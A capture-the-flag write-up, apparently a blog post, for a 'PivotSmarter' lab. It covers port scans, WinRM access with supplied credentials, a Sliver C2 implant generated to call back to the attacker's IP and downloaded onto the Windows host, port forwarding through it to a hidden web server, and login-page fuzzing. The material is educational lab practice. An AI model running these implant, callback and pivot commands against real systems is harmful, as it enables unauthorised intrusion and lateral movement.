---
title: "HackSmarter - PivotSmarter (Easy)"
date: 2026-12-09 00:35:05 +0800
categories: [Security Labs, Hack Smarter]
tags: [Lateral Movement, Linux, Windows, Sliver]
---

# PivotSmarter (Easy)

## **Objective**

You're a penetration tester on the Hack Smarter Red Team. During the engagement, you have discovered credentials for a web server but your attack machine does NOT have direct access to port 80 on the web server.

#### **Your goal:**

1. Connect to the Windows Server.
2. Use the Windows Server as a pivot point to access the web server.
3. Discover the login for the web server.
4. Log in to demonstrate impact (and retrieve the flag).

#### **Windows Server - Credentials**

```
j.smithHackSmarter123
```

#### **Web Server - Credentials**

```
t.ramsbeyHackSmarter123321123
```

I will add the following entries to `/etc/hosts`.

```bash
10.1.4.250      pivotsmarter_web.hsm
10.1.162.224    pivotsmarter_windows.hsm
```

---

## Port Scanning

### Web Server

The Web Server is a Linux Machine.

```bash
─$ rustscan -a pivotsmarter_web.hsm -- -A -oN nmap-web.log

...

Scanning pivotsmarter_web.hsm (10.1.4.250) [1 port]
Discovered open port 22/tcp on 10.1.4.250

...

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 7e:1f:d8:17:0b:a5:92:86:50:9c:3f:1e:44:93:4f:4b (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBB0TUlDcyPAK8xhbOi38ISbu4AERiXKRtVPMgKZ6EKEnUuaHz6Up8nDPq4D5qMMaX71yeGhld98D5Nyv/LbFYB4=
|   256 38:0d:2f:1d:9f:b2:45:7d:bb:dc:60:a9:b8:9f:bd:92 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINJ/VLzg6bkL/9UN0kOIVO3Mmiz9IP5A8N2Hk1Wns8fc
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Linux 4.X|2.6.X|3.X|5.X (97%)
OS CPE: cpe:/o:linux:linux_kernel:4.15 cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:5 cpe:/o:linux:linux_kernel:6
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Linux 4.15 (97%), Linux 2.6.32 - 3.13 (91%), Linux 3.10 - 4.11 (91%), Linux 3.2 - 4.14 (91%), Linux 4.15 - 5.19 (91%), Linux 5.0 - 5.14 (91%), Linux 5.14 - 6.8 (91%), Linux 2.6.32 - 3.10 (90%), Linux 5.4 - 5.15 (89%)
No exact OS matches for host (test conditions non-ideal).
```

The SSH service is using key-based authentication, so the `t.ramsbey` credentials need to wait longer.

```bash
└─$ ssh t.ramsbey@pivotsmarter_web.hsm

...

t.ramsbey@pivotsmarter_web.hsm: Permission denied (publickey).
```

As the objective suggests, port 80 is not open. So the focus should be on the Windows Server.

---

### Windows Server

The Windows Server has way more open ports.

```bash
└─$ rustscan -a pivotsmarter_windows.hsm -- -A -oN nmap-windows.log

...

Scanning pivotsmarter_windows.hsm (10.1.162.224) [6 ports]
Discovered open port 139/tcp on 10.1.162.224
Discovered open port 445/tcp on 10.1.162.224
Discovered open port 5985/tcp on 10.1.162.224
Discovered open port 5357/tcp on 10.1.162.224
Discovered open port 135/tcp on 10.1.162.224
Discovered open port 47001/tcp on 10.1.162.224

..

PORT      STATE SERVICE       REASON          VERSION
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds? syn-ack ttl 126
5357/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Service Unavailable
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
47001/tcp open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Microsoft Windows Server 2016 (94%), Microsoft Windows 11 24H2 - 25H2 (93%), Microsoft Windows Server 2022 (92%), Microsoft Windows Server 2012 R2 (91%), Microsoft Windows 10 1703 or Windows 11 21H2 - 23H2 (90%), Microsoft Windows Server 2019 (89%), Microsoft Windows 11 24H2 (88%), Microsoft Windows Server 2012 (88%), Microsoft Windows Server 2012 Data Center (88%), Microsoft Windows 10 1703 (87%)
No exact OS matches for host (test conditions non-ideal).
```

I will check for readable SMB shares first.

---

## SMB Enumeration

There are no special SMB shares on the server.

```bash
└─$ smbmap -H pivotsmarter_windows.hsm -u 'j.smith' -p 'HackSmarter123'

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)                                                          
                                                                                                                             
[+] IP: 10.1.162.224:445        Name: pivotsmarter_windows.hsm  Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share                                                                                                                                               
        IPC$                                                    READ ONLY       Remote IPC                                                                                                                                                  
[*] Closed 1 connections   
```

I also perform an RID brute force to find the valid users.

```bash
└─$ nxc smb  pivotsmarter_windows.hsm -u 'j.smith' -p 'HackSmarter123' --rid                                                                                                                                                                
SMB         10.1.162.224    445    EC2AMAZ-IIE0STR  [*] Windows Server 2022 Build 20348 x64 (name:EC2AMAZ-IIE0STR) (domain:EC2AMAZ-IIE0STR) (signing:False) (SMBv1:None)
SMB         10.1.162.224    445    EC2AMAZ-IIE0STR  [+] EC2AMAZ-IIE0STR\j.smith:HackSmarter123 
SMB         10.1.162.224    445    EC2AMAZ-IIE0STR  500: EC2AMAZ-IIE0STR\Administrator (SidTypeUser)
SMB         10.1.162.224    445    EC2AMAZ-IIE0STR  501: EC2AMAZ-IIE0STR\Guest (SidTypeUser)
SMB         10.1.162.224    445    EC2AMAZ-IIE0STR  503: EC2AMAZ-IIE0STR\DefaultAccount (SidTypeUser)
SMB         10.1.162.224    445    EC2AMAZ-IIE0STR  504: EC2AMAZ-IIE0STR\WDAGUtilityAccount (SidTypeUser)
SMB         10.1.162.224    445    EC2AMAZ-IIE0STR  513: EC2AMAZ-IIE0STR\None (SidTypeGroup)
SMB         10.1.162.224    445    EC2AMAZ-IIE0STR  1000: EC2AMAZ-IIE0STR\j.smith (SidTypeUser)
```

However, there are way too few users.

```bash
Administrator
Guest
j.smith
```

Also, the Administrator does not share the same password as `j.smith`. 

---

## WinRM

WinRM (port 5985) is open and accessible. So I tried to use Evil-WinRM with the  `j.smith` account.

```bash
└─$ evil-winrm -i pivotsmarter_windows.hsm -u j.smith -p HackSmarter123
                                        
....
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\j.smith\Documents> whoami
ec2amaz-iie0str\j.smith
*Evil-WinRM* PS C:\Users\j.smith\Documents> whoami /groups /priv

GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users        Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                   Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

It worked! But the account do not have any more powerful privileges or groups I can get advantage of.

I also check if the user touches port 80 of the Web Server.

```bash
*Evil-WinRM* PS C:\> curl http://10.1.4.250

StatusCode        : 200
StatusDescription : OK
Content           : <!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
                    <html xmlns="http://www.w3.org/1999/xhtml">
                      <!--
                        Modified from the Debia...
RawContent        : HTTP/1.1 200 OK
                    Vary: Accept-Encoding
                    Keep-Alive: timeout=5, max=100
                    Connection: Keep-Alive
                    Accept-Ranges: bytes
                    Content-Length: 10671
                    Content-Type: text/html
                    Date: Tue, 08 Dec 2026 13:32:35 GM...
Forms             : {}
Headers           : {[Vary, Accept-Encoding], [Keep-Alive, timeout=5, max=100], [Connection, Keep-Alive], [Accept-Ranges, bytes]...}
Images            : {@{innerHTML=; innerText=; outerHTML=<IMG class=floating_element style="HEIGHT: 146px; WIDTH: 184px" alt="Ubuntu Logo" src="icons/ubuntu-logo.png">; outerText=; tagName=IMG; class=floating_element; style=HEIGHT: 146px; WIDTH:
                    184px; alt=Ubuntu Logo; src=icons/ubuntu-logo.png}}
InputFields       : {}
Links             : {@{innerHTML=manual; innerText=manual; outerHTML=<A href="/manual">manual</A>; outerText=manual; tagName=A; href=/manual}, @{innerHTML=public_html; innerText=public_html; outerHTML=<A
                    href="http://httpd.apache.org/docs/2.4/mod/mod_userdir.html" rel=nofollow>public_html</A>; outerText=public_html; tagName=A; href=http://httpd.apache.org/docs/2.4/mod/mod_userdir.html; rel=nofollow}, @{innerHTML=existing bug
                    reports; innerText=existing bug reports; outerHTML=<A href="https://bugs.launchpad.net/ubuntu/+source/apache2" rel=nofollow>existing bug reports</A>; outerText=existing bug reports; tagName=A;
                    href=https://bugs.launchpad.net/ubuntu/+source/apache2; rel=nofollow}}
ParsedHtml        : System.__ComObject
RawContentLength  : 10671
```

The cURL command ran successfully. Now it’s time to do a port Forwarding so that the web port can be accessed by the attacker machine.

---

## Port Forwarding (Sliver)

I used Sliver for the port forwarding.

First, generate the implant.

```bash
[127.0.0.1] sliver > generate --mtls 10.200.136.172:443 -o windows -a amd64 -f exe -s sliver.exe
```

Then, start the mTLS listener.

```bash
[127.0.0.1] sliver > mtls -L 10.200.136.172 -l 443

[*] Starting mTLS listener ...

[*] Successfully started job #2
```

I then used Python `http.server` module to open up a web server to transfer the implant.

```bash
*Evil-WinRM* PS C:\Users\j.smith> wget http://10.200.136.172:1234/sliver.exe -o sliver.exe
```

Execute the implant to establish a new connection.

```bash
[*] Session 65b96e20 PROPER_PERCH - 10.1.162.224:53056 (EC2AMAZ-IIE0STR) - windows/amd64 - Tue, 08 Dec 2026 23:20:25 HKT

                     
[127.0.0.1] sliver > sessions 

 ID         Name           Transport   Remote Address       Hostname          Username   Process (PID)                        Integrity   Operating System   Locale   Last Message                             Health  
========== ============== =========== ==================== ================= ========== ==================================== =========== ================== ======== ======================================== =========
 65b96e20   PROPER_PERCH   mtls        10.1.162.224:53056   EC2AMAZ-IIE0STR   j.smith    C:\Users\j.smith\sliver.exe (3388)   -           windows/amd64      en-US    Tue Dec  8 23:20:25 HKT 2026 (10s ago)   [ALIVE] 
```

With the session ready, I can create a [In-band Port Forward](https://zenn.dev/yentv/articles/0d6f46352ccd04#13.2-in-band-port-forward) to bind the localhost port 8443 to the Web Server port 80.

```bash
[127.0.0.1] sliver (PROPER_PERCH) > portfwd add --remote 10.1.4.250:80 --bind 127.0.0.1:8443

[*] Port forwarding 127.0.0.1:8443 -> 10.1.4.250:80
```

I can now go to port 8443 and see the Apache2 default page.

![image.png](assets/images/PivotSmarter/image.png)

---

## Finding the Login Page

Now it is time to fuzz the login page. I found the `Logins.fuzz.txt` to be very useful.

```bash
└─$ ffuf -u http://127.0.0.1:8443/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/Logins.fuzz.txt 

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://127.0.0.1:8443/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/Logins.fuzz.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

login.html              [Status: 200, Size: 423, Words: 49, Lines: 6, Duration: 265ms]
?page=auth.inc          [Status: 200, Size: 10671, Words: 3496, Lines: 364, Duration: 418ms]
?page=auth.inc.php      [Status: 200, Size: 10671, Words: 3496, Lines: 364, Duration: 422ms]
?page=admin.auth.inc    [Status: 200, Size: 10671, Words: 3496, Lines: 364, Duration: 438ms]
:: Progress: [89/89] :: Job [1/1] :: 93 req/sec :: Duration: [0:00:01] :: Errors: 0 ::
```

Now it is finally time to enter the `t.ramsbey` credentials.

![image.png](assets/images/PivotSmarter/image%201.png)

The successful login rewards me with the flag :D.

![image.png](assets/images/PivotSmarter/image%202.png)